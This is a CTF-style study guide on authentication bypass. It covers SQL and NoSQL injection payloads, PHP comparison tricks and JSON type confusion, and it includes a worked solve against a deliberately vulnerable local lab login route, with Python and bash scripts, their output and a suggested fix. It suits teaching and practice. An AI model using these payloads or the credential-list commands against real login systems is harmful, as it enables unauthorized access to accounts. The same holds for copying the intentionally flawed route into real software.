# Authentication Bypass

> **Category:** Web · Auth · **Difficulty:** Beginner → Intermediate · **Lab demo:** `solves/s24_authbypass.py` (verified ✔)
> **Related:** [08 SQLi](../../challenge-types/sql-injection/README.md) · [07 Cookies](../../challenge-types/cookie-and-session-analysis/README.md) · [27 JWT](../../challenge-types/jwt-vulnerabilities/README.md) · [29 Password reset](../../challenge-types/password-reset-weaknesses/README.md)
> **Practice first:** exercise W24 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** Logging in as someone (usually admin) **without their password** by exploiting how the login is checked, not by guessing the password.
- **Objective:** An authenticated session as a privileged user.
- **Concepts:** Comparison semantics (types, null, loose equality), injection in auth queries, logic errors (multi-step flows, default accounts), and what the server trusts.
- **Why organisers use it:** Login forms are universal, and the bugs are varied and instructive.
- **Difficulty:** Beginner (SQLi `admin'-- -`, default creds) to Intermediate (type juggling, NoSQL, logic flaws).

## Recognition
- **Descriptions:** "Only the admin can log in", "Our login is unbreakable", "We migrated admin to SSO", "Legacy login still works".
- **Signals and the bypass family to try:**

| You see | Try |
|---|---|
| Classic HTML form, SQL backend | `admin'-- -`, `' OR 1=1-- -` → [08](../../challenge-types/sql-injection/README.md) |
| JSON login body | type confusion: `null`, `true`, `0`, `[]`, `{}` · NoSQL `{"$ne": null}` |
| PHP backend | loose comparison `==`: `"0e123" == "0e456"` (magic hashes), `0 == "abc"` (PHP 7), `strcmp(array, str)` returns NULL |
| Multi-step login (password → OTP) | skip step 2 by browsing directly; reuse step-1 cookie |
| "Remember me" / role cookie | tamper → [07](../../challenge-types/cookie-and-session-analysis/README.md) |
| Rate-limit-free login + hint of weak password | small wordlist (rockyou top 1000) |
| Response says "user not found" vs "wrong password" | username enumeration first |

## Prerequisites
- **Essential:** How the server compares secrets. Any comparison that can be satisfied by something other than the right password is a bypass: `stored == supplied` when both can be `None`/`null`; PHP `==` coercion; SQL string concatenation.
- **Helpful:**
  - **JSON preserves types** (`null`, booleans, arrays, objects); HTML forms send only strings. A JSON login endpoint is a type-confusion candidate.
  - Express/qs parses `password[$ne]=x` in forms as an object, so NoSQL operators work even without JSON.
  - Magic hashes: `md5('240610708')` = `0e462097431906509019562988736854`, which PHP `==` treats as 0.
- **Advanced:** Response manipulation (client trusts `{"success":false}` → change it in Burp); OAuth/SAML logic ([37](../../challenge-types/oauth-weaknesses/README.md)); 2FA bypass (brute-force 4–6 digit OTPs without rate limits, reusing codes).

## Tools
| Tool | Use | Command |
|---|---|---|
| Burp Repeater | Change types and values in the JSON body | edit `"password": null` |
| Python requests (`json=`) | Script type probes | see solve |
| `response_analyzer.py --json-body` | Batch values into a JSON field | `--json-body '{"username":"admin","password":"FUZZ"}'` (string values only; use requests for null/true) |
| ffuf / hydra | Small credential lists (if rules allow) | `ffuf -u t/login -X POST -d 'u=admin&p=FUZZ' -w top1000.txt -fr 'invalid'` |

### Scripts and automation
- **Type-juggling sweep** (works for any JSON login: edit URL/field names):
  ```python
  import requests
  for v in [None, True, False, 0, 1, [], {}, "", ["admin"], {"$ne": None}, {"$gt": ""}]:
      r = requests.post(URL, json={"username": "admin", "password": v})
      print(f"{v!r:20} {r.status_code} {r.text[:80]}")
  ```
- **Form-encoded NoSQL operators:** `curl -d 'username=admin&password[$ne]=x' http://t/login`.

## Solving workflow
1. **Observe a failed login** and note the request format (form vs JSON), the response and its status.
2. **Username enumeration:** compare a real-looking user (`admin`) with a random one. Different messages, lengths or timings confirm valid users.
3. **Default credentials:** `admin:admin`, `admin:password`, and anything leaked in comments ([03](../../challenge-types/source-code-inspection/README.md)) or docs.
4. **Injection:** `admin'-- -` and `' OR 1=1-- -` in the username field (SQL); `{"$ne":null}` (NoSQL).
5. **Type confusion (JSON):** send `password` as `null`, `true`, `0`, `[]`, `{}`, `""`. *Why:* code like `stored == supplied` or `if (!password)` behaves unexpectedly with non-strings.
6. **Flow logic:** for multi-step logins, request post-login pages right after step 1; replay or omit parameters (`otp=`, `step=2`).
7. **Response manipulation:** if the *client* decides based on the response, intercept and flip it.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"The admin account moved to single sign-on, so it doesn't even have a local password anymore. Try logging in as admin, we dare you."* Target: `POST http://localhost:5000/auth/login` (JSON).

**Vulnerable code:**
<!-- BEGIN lab-source routes/auth.py:auth_login -->
_Vulnerable code: `challenges/web/scripts/lab/routes/auth.py`_

```python
@bp.post("/auth/login")
def auth_login():
    body = request.get_json(silent=True) or {}
    user, pw = body.get("username"), body.get("password")
    if user in LOCAL_USERS and LOCAL_USERS[user] == pw:     # None == None -> True
        msg = FLAGS["24"] if user == "admin" else "welcome"
        return {"logged_in": user, "message": msg}
    return {"error": "invalid credentials"}, 401
```
<!-- END lab-source routes/auth.py:auth_login -->

**Solve script:**
<!-- BEGIN demo-code s24 -->
_File: `challenges/web/scripts/lab/solves/s24_authbypass.py`_

```python
"""24 Authentication bypass: JSON lets us send null; the admin account has no password (None)."""
import requests
from common import BASE, step, show, find_flag, done

URL = f"{BASE}/auth/login"


def login(body):
    r = requests.post(URL, json=body)
    return r.status_code, r.text.strip()


step("Baseline")
show("alice correct", login({"username": "alice", "password": "alice-pass-123"}))
show("admin guess", login({"username": "admin", "password": "admin"}))
flag = None
step("Type juggling probes: JSON can carry types a form cannot")
for pw in [None, True, 0, [], {}, ""]:
    code, body = login({"username": "admin", "password": pw})
    print(f"    password={pw!r:6} -> {code} {body[:80]}")
    if find_flag(body):
        flag = find_flag(body)
done(flag)
```
<!-- END demo-code s24 -->

**Actual output:**
<!-- BEGIN demo-output s24 -->
```text
$ python3 solves/s24_authbypass.py
[*] Baseline
    alice correct: (200, '{"logged_in":"alice","message":"welcome"}')
    admin guess: (401, '{"error":"invalid credentials"}')
[*] Type juggling probes: JSON can carry types a form cannot
    password=None   -> 200 {"logged_in":"admin","message":"FLAG{null_equals_null}"}
    password=True   -> 401 {"error":"invalid credentials"}
    password=0      -> 401 {"error":"invalid credentials"}
    password=[]     -> 401 {"error":"invalid credentials"}
    password={}     -> 401 {"error":"invalid credentials"}
    password=''     -> 401 {"error":"invalid credentials"}
[+] FLAG: FLAG{null_equals_null}
```
<!-- END demo-output s24 -->

**Interpretation:** The hint ("doesn't even have a local password") suggests the stored value is empty or None. JSON lets us send `null`, which Python receives as `None`, and `None == None` is `True`. Only `null` worked; `true`, `0`, `[]`, `{}` and `""` all failed, which pins down exactly which comparison was weak.

**Why it works:** The check compares a possibly-missing stored password with attacker input without first requiring that both exist and are strings. A fix: reject non-string input (`isinstance(pw, str)`), skip accounts without local passwords, and compare password **hashes** with a constant-time function.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s24 -->
_File: `challenges/web/scripts/lab/solves/s24_authbypass.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 24 Auth bypass from a Kali terminal: JSON can send types a form can't; try null/true/0/[]/{} as the password.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5000/auth/login
for pw in '"admin"' null true 0 '[]' '{}' '""'; do
  printf '%-8s -> %s\n' "$pw" "$(curl -s -H 'Content-Type: application/json' -d "{\"username\":\"admin\",\"password\":$pw}" $U | head -c 120)"
done | tee /tmp/wk/w24
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w24 | head -1)"
```
<!-- END demo-kali s24 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s24 -->
```text
$ bash solves/s24_authbypass.sh
"admin"  -> {"error":"invalid credentials"}
null     -> {"logged_in":"admin","message":"FLAG{null_equals_null}"}
true     -> {"error":"invalid credentials"}
0        -> {"error":"invalid credentials"}
[]       -> {"error":"invalid credentials"}
{}       -> {"error":"invalid credentials"}
""       -> {"error":"invalid credentials"}
[+] FLAG: FLAG{null_equals_null}
```
<!-- END demo-kali-output s24 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Testing only strings:** HTML forms can't send `null`; you must send JSON yourself.
- **Ignoring the hint text:** "SSO-only", "no password", "legacy" all point to empty-value comparisons.
- **Brute-forcing first:** slow, noisy, and often banned. Logic bugs come first.
- **Missing `Content-Type: application/json`:** the server may parse nothing (use `json=` in requests).
- **Dead end:** all types rejected, injection-safe, no flow bugs. Then look for session/cookie forging ([07](../../challenge-types/cookie-and-session-analysis/README.md)) or password reset ([29](../../challenge-types/password-reset-weaknesses/README.md)).

### Advanced techniques and variations
- **PHP `strcmp` bypass:** `password[]=x` makes `strcmp()` return NULL, and `NULL == 0` is true.
- **Magic hashes** for `md5($pw) == $stored` where stored starts `0e` + digits: submit a known magic plaintext.
- **NoSQL regex extraction:** `{"password":{"$regex":"^a"}}`, extracted character by character (blind).
- **Case/Unicode normalisation:** registering `Admin` or `ᴬdmin` may collide with `admin` after normalisation.
- **Race in login rate limit** ([30](../../challenge-types/race-conditions/README.md)) to brute-force OTPs.

## Quick reference
| | |
|---|---|
| **Recognise** | login form; "admin only"; JSON login; PHP backend |
| **First 3 actions** | `admin'-- -` · JSON types (`null`/`true`/`[]`/`{}`) · `{"$ne":null}` |
| **Tools** | Burp, requests `json=`, ffuf (if allowed) |
| **Key payloads** | `admin'-- -` · `{"password":null}` · `password[$ne]=x` · `password[]=x` (PHP strcmp) |
| **Next steps** | session obtained → find admin-only pages/flag |
| **Pitfalls** | strings only, ignoring hints, brute-forcing first |
